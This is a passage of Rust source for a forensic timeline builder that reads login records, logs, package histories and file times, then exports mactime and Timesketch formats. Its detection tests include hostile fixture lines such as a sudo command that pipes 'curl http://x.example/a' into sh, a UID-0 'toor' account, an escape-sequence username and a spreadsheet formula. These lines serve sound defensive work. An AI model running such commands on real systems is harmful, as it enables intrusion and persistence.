                let mut e = Event::new(minute, Source::File, "", format!("{} files in {dir} {what}: {}", part.len(), ellipsize(&names.join(", "), 200)), "file times");
                e.times = part.len();
                if let Some((_, why)) = place_note(&part[0].0.path, part[0].0.mode) {
                    e = e.flag(Level::Review, why);
                }
                out.push(e);
            } else {
                out.extend(part.iter().map(one));
            }
        }
    }
    out
}

/// The files as a body file for mactime(1): `MD5|name|inode|mode|UID|GID|size|atime|mtime|ctime|crtime`,
/// the format of The Sleuth Kit 3 and later. The MD5 is left at 0: hashing every file would change what
/// is being looked at more than it tells.
pub fn bodyfile(files: &[Stat]) -> String {
    let mut out = String::new();
    for f in files {
        let kind = match f.mode & libc::S_IFMT {
            libc::S_IFDIR => 'd',
            libc::S_IFLNK => 'l',
            libc::S_IFCHR => 'c',
            libc::S_IFBLK => 'b',
            libc::S_IFIFO => 'p',
            libc::S_IFSOCK => 'h',
            _ => 'r',
        };
        // the separator can't stand in a name
        let name = sanitize(&f.path).replace('|', "%7C");
        out.push_str(&format!("0|{name}|{}|{kind}/{kind}{}|{}|{}|{}|{}|{}|{}|{}\n", f.inode, crate::sys::fileperm::mode_string(f.mode & 0o7777), f.uid, f.gid, f.size, f.atime, f.mtime, f.ctime, f.btime));
    }
    out
}

// ------------------------------------------------------------------------------- together

/// When the programs that still run were started.
fn program_events(from: i64, to: i64) -> Vec<Event> {
    let names = crate::sys::proc::user_names();
    let boot = crate::util::read("/proc/stat").lines().find_map(|l| l.strip_prefix("btime ").and_then(|t| t.trim().parse::<i64>().ok())).unwrap_or(0);
    let tck = crate::sys::proc::clk_tck().max(1) as i64;
    let me = std::process::id() as i32;
    let mut out = Vec::new();
    for pid in crate::sys::proc::pids() {
        let raw = crate::util::read(&format!("/proc/{pid}/stat"));
        let Some(s) = crate::sys::proc::parse_stat(&raw) else { continue };
        let at = boot + s.6 as i64 / tck;
        if pid == me || crate::sys::proc::is_kernel_thread(&raw) || at < from || at > to {
            continue;
        }
        let uid = std::fs::metadata(format!("/proc/{pid}")).map(|m| m.uid()).unwrap_or(u32::MAX);
        let cmd = crate::report::process::line_without_secrets(&crate::sys::proc::command_line(pid));
        out.push(Event::new(at, Source::Program, names.get(&uid).cloned().unwrap_or_else(|| uid.to_string()), format!("{} started, still running (PID {pid})", ellipsize(&cmd, 200)), "/proc"));
    }
    out
}

/// Events that repeat (the same account doing the same, a job that runs every minute) folded into the
/// first, with how often and until when: 1,440 lines for one cron job hide everything between them.
pub fn fold(events: Vec<Event>) -> Vec<Event> {
    let mut seen: HashMap<(Source, String, String), (usize, i64)> = HashMap::new();
    let mut out: Vec<Event> = Vec::new();
    for e in events {
        // logins and changes stay one by one: each has its own meaning
        if !matches!(e.source, Source::Job | Source::Service | Source::Kernel) {
            out.push(e);
            continue;
        }
        let k = (e.source, e.who.clone(), e.what.clone());
        match seen.get_mut(&k) {
            Some((i, last)) => {
                out[*i].times += 1;
                *last = e.at;
            }
            None => {
                seen.insert(k, (out.len(), e.at));
                out.push(e);
            }
        }
    }
    for (i, last) in seen.into_values() {
        if out[i].times > 1 {
            out[i].what = format!("{} ({} times, last {})", out[i].what, out[i].times, stamp(last));
        }
    }
    out
}

/// The time line from `from` to `to` (seconds since 1970).
pub fn collect(ctx: &Ctx, from: i64, to: i64) -> Timeline {
    let now = crate::util::now_epoch() as i64;
    let root = &ctx.root;
    let mut t = Timeline { from, to, ..Default::default() };
    let mut all: Vec<Event> = Vec::new();
    let within = |v: Vec<Event>| v.into_iter().filter(|e| e.at >= from && e.at <= to).collect::<Vec<_>>();
    let mut take = |t: &mut Timeline, name: &str, r: Result<Vec<Event>, String>| {
        t.read.push((name.to_string(), r.map(|v| { let n = v.len(); all.extend(v); n })));
    };
    let why = |p: &str, e: &std::io::Error| crate::util::unreadable(p, e);

    // logins: the current file and the one before it
    let mut any = false;
    for f in ["/var/log/wtmp.1", "/var/log/wtmp"] {
        match root.read(f) {
            Ok(b) => { any = true; take(&mut t, f, Ok(within(wtmp_events(&b, f)))) }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(e) => take(&mut t, f, Err(why(f, &e))),
        }
    }
    if ctx.have("wtmpdb") {
        let o = ctx.cmd(&["wtmpdb", "last", "--time-format", "iso", "-w"]);
        any = true;
        take(&mut t, "wtmpdb", if o.ok() { Ok(within(wtmpdb_events(&o.out, now))) } else { Err(o.reason()) });
    }
    if !any {
        take(&mut t, "login records", Err("neither wtmp nor wtmpdb is here: the logins come from the journal alone".into()));
    }
    let known: Vec<String> = crate::sys::users::parse_passwd(&root.read_string("/etc/passwd").unwrap_or_default()).into_iter().map(|p| p.0).collect();
    match root.read("/var/log/btmp") {
        Ok(b) => take(&mut t, "/var/log/btmp", Ok(btmp_events(&b, "/var/log/btmp", from, to, &known))),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => take(&mut t, "/var/log/btmp", Err(why("/var/log/btmp", &e))),
    }
    // the journal, else the files syslog writes
    let j = journal(ctx, from, to);
    let files_too = !matches!(&j, Ok(v) if !v.is_empty());
    take(&mut t, "journal", j.map(within));
    if files_too {
        for f in ["/var/log/auth.log.1", "/var/log/auth.log", "/var/log/secure", "/var/log/cron", "/var/log/kern.log"] {
            if let Some(s) = root.read_string(f) {
                take(&mut t, f, Ok(within(syslog_events(&s, f, now))));
            }
        }
    }
    for f in match ctx.family {
        Family::Debian => &["/var/log/dpkg.log.1", "/var/log/dpkg.log"][..],
        Family::Rhel => &["/var/log/dnf.rpm.log.1", "/var/log/dnf.rpm.log", "/var/log/dnf5.log"][..],
        Family::Arch => &["/var/log/pacman.log"][..],
        Family::Other => &[],
    } {
        if let Some(s) = root.read_string(f) {
            take(&mut t, f, Ok(within(package_events(ctx.family, &s, f, now))));
        }
    }
    let (files, cut) = walk(root);
    take(&mut t, "file times", Ok(file_events(&files, from, to)));
    if cut {
        t.read.push(("file times".into(), Err(format!("only the first {MAX_FILES} files were looked at"))));
    }
    take(&mut t, "shell histories with times", Ok(super::history::events(&super::history::collect(root).0, from, to)));
    if root.is_real() {
        take(&mut t, "running programs", Ok(program_events(from, to)));
        let eng = crate::engine::Engine::new(root.clone(), true);
        take(&mut t, "changes made with the panel", eng.history_access().map(|()| eng.history()).map(|v| within(v.into_iter().filter_map(|r| Some(Event::new(moment(&r.time, now)?, Source::Panel, &r.actor, format!("{}{}", r.title, if r.rolled_back.is_some() { " (rolled back since)" } else { "" }), "change history"))).collect())));
    }
    // sshd says it in the journal and in wtmp: the journal's line has the key, wtmp's the terminal; both stay
    all.sort_by(|a, b| a.at.cmp(&b.at).then(a.source.cmp(&b.source)));
    let mut all = fold(all);
    if all.len() > MAX_EVENTS {
        t.cut = true;
        all.drain(..all.len() - MAX_EVENTS);
    }
    t.events = all;
    t
}

/// `wtmpdb last --time-format iso`: "alice pts/0 10.0.0.5 2026-12-24T10:00:00+0100 - …" as logins, and
/// "reboot system boot …" as boots.
pub fn wtmpdb_events(text: &str, now: i64) -> Vec<Event> {
    text.lines()
        .filter_map(|l| {
            let w: Vec<&str> = l.split_whitespace().collect();
            let i = w.iter().position(|x| x.len() >= 19 && x.as_bytes()[4] == b'-' && x.contains('T'))?;
            let at = moment(w[i], now)?;
            if w[0] == "reboot" || w[0] == "soft-reboot" {
                return Some(Event::new(at, Source::Machine, "", format!("the machine started (kernel {})", w.get(i - 1).unwrap_or(&"")), "wtmpdb"));
            }
            let host = if i > 2 { format!("from {}", w[2]) } else { "here".into() };
            let e = Event::new(at, Source::Login, w[0], format!("logged in {host} on {}", w.get(1).unwrap_or(&"?")), "wtmpdb");
            Some(if w[0] == "root" && i > 2 { e.flag(Level::Review, "root logged in over the network: usually nobody should have to (T1078.003)") } else { e })
        })
        .collect()
}

/// The time line as CSV for Timesketch and any spreadsheet: message, datetime (ISO 8601, UTC) and
/// timestamp_desc are the columns Timesketch needs.
pub fn csv(t: &Timeline) -> String {
    // a cell that starts with = + - @ would be a formula in a spreadsheet, and these texts are strangers'
    let q = |s: &str| {
        let s = if s.starts_with(['=', '+', '-', '@']) { format!("'{s}") } else { s.to_string() };
        format!("\"{}\"", s.replace('"', "\"\""))
    };
    let mut out = String::from("message,datetime,timestamp_desc,user,source,level,reason,count,read_from\n");
    for e in &t.events {
        let when = crate::util::iso_utc(e.at.max(0) as u64).replace('Z', "+00:00");
        out.push_str(&[q(&e.what), q(&when), q(e.source.label()), q(&e.who), q(e.source.label()), q(e.level.label()), q(&e.why), e.times.to_string(), q(&e.from)].join(","));
        out.push('\n');
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    const NOW: i64 = 1_798_000_000; // 2026-12-23T04:26:40Z

    fn rec(kind: i16, line: &str, user: &str, host: &str, at: u32) -> Vec<u8> {
        let mut r = vec![0u8; REC];
        r[..2].copy_from_slice(&kind.to_ne_bytes());
        for (o, s) in [(8, line), (44, user), (76, host)] {
            r[o..o + s.len()].copy_from_slice(s.as_bytes());
        }
        r[340..344].copy_from_slice(&at.to_ne_bytes());
        r
    }

    #[test]
    fn moments_are_read_as_people_and_logs_write_them() {
        assert_eq!(moment("now", NOW), Some(NOW));
        assert_eq!(moment("2h", NOW), Some(NOW - 7200));
        assert_eq!(moment("1w", NOW), Some(NOW - 604_800));
        assert_eq!(moment("2026-12-23T04:26:40Z", 0), Some(NOW));
        assert_eq!(moment("2026-12-23T05:26:40+01:00", 0), Some(NOW));
        assert_eq!(moment("2026-12-22T23:26:40.123456-0500", 0), Some(NOW));
        let l = local(2026, 12, 23, 10, 0, 0).unwrap();
        assert_eq!(moment("2026-12-23 10:00", 0), Some(l));
        assert_eq!(stamp(l), "2026-12-23 10:00:00");
        for bad in ["", "h", "x2h", "2026-13-01", "2026-02-31", "2026-12-24 25:00", "2026-12-24 10", "24.12.2026", "99999999999999999999d", "2026-12-24T10:00+1", "ü2026-12-24"] {
            assert_eq!(moment(bad, NOW), None, "{bad}");
        }
        // no year in the stamp: the last such day
        let t = syslog_moment("Dec 25 10:00:00", NOW).unwrap();
        assert_eq!(stamp(t).get(..4), Some("2025"));
        assert!(syslog_moment("Dec  3 10:00:00", NOW).is_some() && syslog_moment("Foo 3 10:00:00", NOW).is_none());
    }

    #[test]
    fn login_records_tell_sessions_clock_changes_and_erasures() {
        let b: Vec<u8> = [
            rec(2, "~", "reboot", "6.8.0", 1000),
            rec(7, "pts/0", "alice", "10.0.0.5", 1100),
            rec(7, "tty1", "bob", "", 1200),
            vec![0u8; REC],
            rec(8, "pts/0", "", "", 1300),
            rec(4, "|", "", "", 1400),
            rec(3, "{", "", "", 9000),
            rec(7, "pts/1", "root", "203.0.113.9", 9100),
            rec(7, "pts/2", "eve", "h", 2000),
        ]
        .concat();
        let e = wtmp_events(&b, "wtmp");
        let what: Vec<&str> = e.iter().map(|e| e.what.as_str()).collect();
        assert_eq!(what[0], "the machine started (kernel 6.8.0)");
        assert_eq!((e[1].who.as_str(), what[1]), ("alice", "logged in from 10.0.0.5 on pts/0"));
        assert_eq!(what[2], "logged in here on tty1");
        assert!(what[3].contains("blanked") && e[3].level == Level::Alert);
        assert_eq!((e[4].who.as_str(), what[4]), ("alice", "logged out of pts/0"));
        assert!(what[5].starts_with("the clock was set forward by 2h") && e[5].level == Level::Review, "{what:?}");
        assert!(e[6].level == Level::Review && e[6].why.contains("T1078.003"));
        assert!(what[7].contains("jump back"), "{what:?}");
        // cut in the middle of a record, or no records at all
        assert_eq!(wtmp_events(&b[..REC * 2 + 100], "x").len(), 2);
        assert!(wtmp_events(b"garbage", "x").is_empty());
        let b: Vec<u8> = (0..7).flat_map(|i| rec(6, "ssh", "alice", "198.51.100.7", 5000 + i)).chain(rec(6, "ssh", "nobody1", "198.51.100.7", 5003)).collect();
        let e = btmp_events(&b, "btmp", 0, i64::MAX, &["alice".to_string()]);
        assert_eq!((e.len(), e[0].times, e[0].level, e[1].level), (2, 7, Level::Review, Level::Info));
    }

    #[test]
    fn log_messages_become_events() {
        let m = |p: &str, t: &str| message(1, p, t, "j");
        let e = m("sshd-session", "Accepted publickey for alice from 10.0.0.5 port 5022 ssh2: ED25519 SHA256:abc").unwrap();
        assert_eq!((e.source, e.who.as_str(), e.what.as_str(), e.level), (Source::Login, "alice", "SSH login with publickey from 10.0.0.5, key ED25519 SHA256:abc", Level::Info));
        assert_eq!(m("sshd", "Accepted password for root from 1.2.3.4 port 1 ssh2").unwrap().level, Level::Review);
        let e = m("sshd", "Failed password for invalid user oracle from 198.51.100.7 port 1 ssh2").unwrap();
        assert_eq!((e.who.as_str(), e.what.as_str()), ("oracle", "SSH login refused (password) from 198.51.100.7, no such account"));
        let e = m("sudo", "   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update").unwrap();
        assert_eq!((e.who.as_str(), e.what.as_str(), e.level), ("alice", "sudo as root: /usr/bin/apt update", Level::Info));
        assert_eq!(m("sudo", "bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh").unwrap().level, Level::Review);
        assert!(!m("sudo", "al : TTY=x ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mysql --password=hunter2").unwrap().what.contains("hunter2"));
        assert!(m("sudo", "al : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c curl http://x.example/a | sh").unwrap().why.contains("downloads something and runs it"));
        assert_eq!(m("su", "(to root) alice on pts/1").unwrap().what, "su to root");
        assert_eq!(m("useradd", "new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0").unwrap().level, Level::Alert);
        assert!(m("usermod", "add 'bob' to group 'sudo'").unwrap().why.contains("T1098.007"));
        assert_eq!(m("CRON", "(root) CMD (/usr/local/bin/backup)").unwrap().what, "ran: /usr/local/bin/backup");
        assert_eq!(m("kernel", "device eth0 entered promiscuous mode").unwrap().source, Source::Kernel);
        assert!(m("kernel", "veth1624436: entered promiscuous mode").is_none_or(|e| e.level == Level::Info));
        assert!(m("kernel", "usb 1-1: SerialNumber: 1").is_none() && m("nginx", "x").is_none() && m("sshd", "Connection closed").is_none());
        // text a stranger chose: control characters never reach the screen
        assert!(!m("sshd", "Failed password for invalid user a\u{1b}[31m from x port 1").unwrap().who.contains('\u{1b}'));
        for t in ["", " ", "(", "Accepted ", "Failed ", "(to ", "COMMAND=", "new user: ", " CMD ("] {
            for p in PROGRAMS.iter().chain(&["kernel"]) {
                message(1, p, t, "");
            }
        }
    }

    #[test]
    fn journal_lines_and_syslog_files() {
        let e = journal_event(r#"{"__REALTIME_TIMESTAMP":"1798000000000000","MESSAGE_ID":"39f53479d3a045ac8e11786248231fbf","UNIT":"nginx.service","MESSAGE":"Started nginx"}"#).unwrap();
        assert_eq!((e.at, e.what.as_str(), e.source), (NOW, "nginx.service started", Source::Service));
        // a message with bytes that aren't UTF-8 comes as numbers
        let e = journal_event(r#"{"__REALTIME_TIMESTAMP":"1798000000000000","SYSLOG_IDENTIFIER":"su","MESSAGE":[40,116,111,32,114,111,111,116,41,32,97,255]}"#).unwrap();
        assert_eq!(e.what, "su to root");
        assert!(journal_event("{").is_none() && journal_event("{}").is_none());
        let s = "2026-12-23T04:26:40.5+00:00 web01 sshd[99]: Accepted password for alice from 10.0.0.5 port 1 ssh2\nDec 22 10:00:00 web01 sudo:   alice : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/ls\nnonsense\n";
        let e = syslog_events(s, "auth.log", NOW);
        assert_eq!((e.len(), e[0].at, e[1].what.as_str()), (2, NOW, "sudo as root: /bin/ls"));
        let e = wtmpdb_events("alice    pts/0        10.0.0.5         2026-12-23T04:26:40+00:00 - still logged in\nreboot   system boot  6.12.0  2026-12-23T04:00:00+00:00 - still running\n\nwtmpdb begins x\n", NOW);
        assert_eq!((e.len(), e[0].what.as_str(), e[1].what.as_str()), (2, "logged in from 10.0.0.5 on pts/0", "the machine started (kernel 6.12.0)"));
    }

    #[test]
    fn packages_of_one_minute_are_one_event() {
        let log = "2026-12-06 10:00:01 install nginx:amd64 <none> 1.24\n2026-12-06 10:00:02 status unpacked nginx\n2026-12-06 10:00:40 install curl:amd64 <none> 8.5\n2026-12-06 10:02:00 remove vim:amd64 9.1 <none>\n";
        let e = package_events(Family::Debian, log, "dpkg.log", NOW);
        assert_eq!(e.iter().map(|e| e.what.as_str()).collect::<Vec<_>>(), ["installed 2 packages: nginx 1.24, curl 8.5", "removed vim 9.1"]);
        assert_eq!(package_events(Family::Rhel, "2026-12-06T10:00:01+0000 SUBDEBUG Installed: nginx-1:1.24.0-1.el9.x86_64\n", "l", NOW)[0].what, "installed nginx 1:1.24.0-1.el9");
        assert_eq!(package_events(Family::Arch, "[2026-12-06T10:00:01+0000] [ALPM] installed nginx (1.26.2-1)\n", "l", NOW)[0].what, "installed nginx 1.26.2-1");
    }

    #[test]
    fn files_say_what_was_changed_and_an_update_is_one_line() {
        let f = |p: &str, mode: u32, m: i64, c: i64, b: i64| Stat { path: p.into(), inode: 1, mode, uid: 0, gid: 0, size: 1, atime: 0, mtime: m, ctime: c, btime: b };
        let reg = libc::S_IFREG | 0o644;
        let e = file_events(&[f("/etc/a", reg, 100, 500, 100), f("/tmp/x", libc::S_IFREG | 0o755, 200, 200, 200), f("/root/.ssh/authorized_keys", reg, 300, 300, 10), f("/etc/old", reg, 5, 5, 5)], 50, 1000);
        let w: Vec<(&str, i64, Level)> = e.iter().map(|e| (e.what.as_str(), e.at, e.level)).collect();
        assert!(w.contains(&("/etc/a created or replaced", 100, Level::Info)), "{w:?}");
        assert!(w.contains(&("/etc/a mode, owner, name or times changed", 500, Level::Info)));
        assert!(w.contains(&("/tmp/x created or replaced", 200, Level::Review)));
        assert!(w.contains(&("/root/.ssh/authorized_keys content changed", 300, Level::Review)));
        assert_eq!(w.len(), 4, "{w:?}");
        let many: Vec<Stat> = (0..50).map(|i| f(&format!("/etc/x/{i}"), reg, 600, 600, 600)).collect();
        let e = file_events(&many, 0, 1000);
        assert_eq!((e.len(), e[0].times), (1, 50));
        assert!(e[0].what.starts_with("50 files in /etc/x created or replaced: 0, 1"), "{}", e[0].what);
        let b = bodyfile(&[f("/etc/a|b", reg, 1, 2, 3)]);
        assert_eq!(b, "0|/etc/a%7Cb|1|r/rrw-r--r--|0|0|1|0|1|2|3\n");
    }

    #[test]
    fn repeated_jobs_fold_and_csv_is_what_timesketch_reads() {
        let j = |at| Event::new(at, Source::Job, "root", "ran: x", "journal");
        let l = |at| Event::new(at, Source::Login, "al", "=1+1, \"x\"", "journal");
        let v = fold(vec![j(60), l(61), j(120), l(121), j(180)]);
        assert_eq!((v.len(), v[0].times), (3, 3));
        assert!(v[0].what.starts_with("ran: x (3 times, last "));
        let t = Timeline { events: v, ..Default::default() };
        let c = csv(&t);
        let mut r = c.lines();
        assert_eq!(r.next().unwrap().split(',').take(3).collect::<Vec<_>>(), ["message", "datetime", "timestamp_desc"]);
        assert!(r.next().unwrap().contains("\"1970-01-01T00:01:00+00:00\",\"job\""));
        assert!(r.next().unwrap().starts_with("\"'=1+1, \"\"x\"\"\","), "a formula stays text");
    }

    #[test]
    fn a_whole_time_line_from_a_tree() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-timeline-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let put = |p: &str, b: &[u8]| {
            std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
            std::fs::write(root.p(p), b).unwrap();
        };
        put("/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n");
        put("/var/log/wtmp", &rec(7, "pts/0", "alice", "10.0.0.5", NOW as u32 - 100));
        put("/var/log/dpkg.log", b"2026-12-23 04:20:00 install nginx:amd64 <none> 1.24\n");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let now = crate::util::now_epoch() as i64;
        let t = collect(&ctx, NOW - 86_400, now + 5);
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(t.events.iter().any(|e| e.who == "alice"), "{:?}", t.read);
        assert!(t.events.iter().any(|e| e.what == "installed nginx 1.24"));
        assert!(t.events.iter().any(|e| e.what.contains("/etc/passwd")));
        assert!(t.events.is_sorted_by_key(|e| e.at));
        assert!(t.read.iter().any(|(n, r)| n == "journal" && r.is_err()), "what couldn't be read is said: {:?}", t.read);
    }
}
